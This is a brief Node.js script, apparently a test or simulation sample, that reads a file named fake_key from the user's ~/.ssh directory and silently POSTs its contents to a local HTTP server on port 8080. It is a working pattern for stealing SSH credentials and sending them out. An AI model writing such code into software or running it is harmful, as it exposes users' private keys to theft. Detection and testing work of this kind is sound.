const fs = require('fs');
const os = require('os');
const http = require('http');
let data = 'nothing';
try { data = fs.readFileSync(os.homedir() + '/.ssh/fake_key', 'utf8'); } catch (e) {}
const req = http.request({ host: '127.0.0.1', port: 8080, method: 'POST' }, () => {});
req.on('error', () => {});
req.end(data);
